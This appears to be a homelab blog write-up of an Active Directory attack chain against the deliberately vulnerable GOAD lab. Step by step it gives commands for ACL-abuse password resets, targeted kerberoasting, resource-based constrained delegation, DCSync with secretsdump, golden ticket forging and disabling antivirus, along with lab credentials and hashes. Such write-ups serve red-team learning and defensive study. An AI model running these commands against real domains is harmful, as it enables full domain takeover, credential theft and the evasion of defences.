---
title: GOAD - Attacking the Domain and Laterally Moving
categories:
  - homelab
tags:
  - active-directory
  - red-team
  - goad
  - homelab
---
Continuing from last sections enumeration, we start by looking at bloodhound for our newly compromised account

We can change the password of `jaime.lannister`

![[Pasted image 20261215145039.png]]


Bloodhound has some helpful tooltips, showing us how to abuse each privilege. For this one we can run the following command to the accounts password. 

```
net rpc password "jaime.lannister" "Fak3P@ssword" -U "sevenkingdoms.local"/"tywin.lannister"%"powerkingftw135" -S "192.168.56.10"
```


After compromising jaime, we can see what privileges she has: 


![[Pasted image 20261216143141.png]]


GenericWrite allows us to write some attributes of the target. So we can write an SPN into joffrey's account, which makes him kerberoastable. Once he has a SPN, we request a ticket, and it comes back encrypted with his password hash which we can crack offline. 

```
./targetedKerberoast.py -v -d sevenkingdoms.local -u jaime.lannister -p 'Fak3P@ssword' --dc-ip 192.168.56.10
```

![[Pasted image 20261216144127.png]]

Cracking the hash with hashcat reveals the password is `1killerlion`


Now we continue down the line, and notice that joffrey has writedacl permissions on tyron.lannister



![[Pasted image 20261216144441.png]]


We can grant tyron.lannister GenericAll permissions, then do a force change password against him using the WriteDacl permissions.

```
impacket-dacledit -action 'write' -rights 'FullControl' -principal 'joffrey.baratheon' -target 'tyron.lannister' 'sevenkingdoms.local'/'joffrey.baratheon':'1killerlion'
```

![[Pasted image 20261216145737.png]]


Now we change the password:
```
net rpc password "tyron.lannister" "Fak3P@ssword" -U "sevenkingdoms.local"/"joffrey.baratheon"%"1killerlion" -S "192.168.56.10"
```


![[Pasted image 20261216150326.png]]

and get access!


![[Pasted image 20261216150553.png]]


tyron has the ability to write himself into the small council group, so lets do it. 


```
bloodyAD --host 192.168.56.10 -d sevenkingdoms.local -u tyron.lannister -p 'Fak3P@ssword' add groupMember "Small Council" tyron.lannister
```

![[Pasted image 20261218194737.png]]

Ok, added! Moving down the chain, we can see small council has the rights to add a member to another group. 


![[Pasted image 20261218194745.png]]


```
net rpc group addmem "DragonStone" "tyron.lannister" -U "sevenkingdoms.local"/"tyron.lannister"%"Fak3P@ssword" -S "192.168.56.10"
```

![[Pasted image 20261218194941.png]]


Continuing...


![[Pasted image 20261218195006.png]]

This is a 3 step process for exploiting this misconfiguration. We must:
1. Make ourselves the owner of Kingsguard
2. Grant ourselves a useful permission on it
3. Add ourselves as a member of the group

First we make ourselves the owner:
```
impacket-owneredit -action write -new-owner 'tyron.lannister' -target 'KINGSGUARD' 'sevenkingdoms.local'/'tyron.lannister':'Fak3P@ssword' -dc-ip '192.168.56.10'
```
![[Pasted image 20261218195948.png]]

Second we grant ourselves permissions on it:
```
impacket-dacledit -action 'write' -rights 'WriteMembers' -principal 'tyron.lannister' -target-dn 'CN=KINGSGUARD,OU=CROWNLANDS,DC=SEVENKINGDOMS,DC=LOCAL' 'sevenkingdoms.local'/'tyron.lannister':'Fak3P@ssword'
```
![[Pasted image 20261218200211.png]]

Now we can add ourselves to the group, the same way we did earlier with `bloodyad`

```
bloodyad --host 192.168.56.10 -d sevenkingdoms.local -u tyron.lannister -p 'Fak3P@ssword' add groupMember "Kingsguard" tyron.lannister
```
![[Pasted image 20261218200301.png]]



Okay, next chain we have GenericAll permissions on `stannis.baratheon`, so lets change their password. 

![[Pasted image 20261218200334.png]]

```
net rpc password "stannis.baratheon" "Fak3P@ssword" -U "sevenkingdoms.local"/"tyron.lannister"%"Fak3P@ssword" -S "192.168.56.10"
```
![[Pasted image 20261218200538.png]]


Onto our last chain, yay!

![[Pasted image 20261218201112.png]]


Stannis has genericall permissions against the DC computer. The way we exploit this is by making ourselves authenticate as the computer. Once we act as the computer, we can simply DCSync, get every hash in the domain and root it. So lets do it!


We do this in 3 steps


1. We create an attacker-controlled computer account and add it via impacket's `addcomputer.py` script.

```
impacket-addcomputer -method LDAPS -computer-name "KALI-ATTACKER$" -computer-pass "Fak3P@ssword" -dc-ip 192.168.56.10 'sevenkingdoms.local/stannis.baratheon:Fak3P@ssword'
```
![[Pasted image 20261218201824.png]]

We arent adding anything to the domain yet, just creating on our local system.


2. Configure the target object so the attacker-controlled computer delegates to it. 

```
impacket-rbcd -delegate-from 'KALI-ATTACKER$' -delegate-to "KINGSLANDING$" -action write -dc-ip 192.168.56.10 'sevenkingdoms.local/stannis.baratheon:Fak3P@ssword'
```
![[Pasted image 20261218202015.png]]



3. Get the service ticket for the service name we want to pretend to be admin for. 

```
impacket-getST -spn 'host/kingslanding.sevenkingdoms.local' -impersonate 'Administrator' -dc-ip 192.168.56.10 'sevenkingdoms.local/KALI-ATTACKER$:Fak3P@ssword'
```

Now that we have the admin account's ticket, we can do a DCSync attack and root the domain

First export the ticket so we can pass it to impacket commands:
```
export KRB5CCNAME='Administrator@host_kingslanding.sevenkingdoms.local@SEVENKINGDOMS.LOCAL.ccache'
```


So we pass the ticket with secretsdump to get the Administrator hash

```
impacket-secretsdump -k -no-pass -use-vss -dc-ip 192.168.56.10 'sevenkingdoms.local/Administrator@kingslanding.sevenkingdoms.local'
```

The output is difficult to read, but we get the machine-account hash for kingslanding (ntlm, aes, cbc, etc), NTLM is what we are interested in (at the bottom)

![[Pasted image 20261218224655.png]]


Now we can DCSync properly

![[Pasted image 20261218224856.png]]

And thats game over. 

At this point, I can do whatever I want with the domain. Installing rootkits, deleting/tampering with logs, and so on. 

For demonstration purposes, I'll create a golden ticket as the last step in this blog. 

We need 3 ingredients:
1. krbtgt key
2. domain SID
3. domain FQDN


We're just missing the SID, so lets get that now

```
impacket-lookupsid 'sevenkingdoms.local/KINGSLANDING$@192.168.56.10' -hashes ':bb1a6d0a8f85beef6150ada401bc9e00'
```

![[Pasted image 20261218225318.png]]

Now we can forge the ticket

```
impacket-ticketer -nthash "bb1a6d0a8f85beef6150ada401bc9e00" -domain-sid S-1-5-21-158506862-4270856789-2850283384 -domain sevenkingdoms.local Administrator
```

![[Pasted image 20261218225523.png]]


We can now edit any service, group, etc with our golden ticket.

I was having a really hard time with antivirus. So I had to go back up, grab the administrator hash, evil-winrm in, disable windows AV, and then psexec in using our hash to show RCE proof via PtT

![[Pasted image 20261218233647.png]]
![[Pasted image 20261218234021.png]]

![[Pasted image 20261218234044.png]]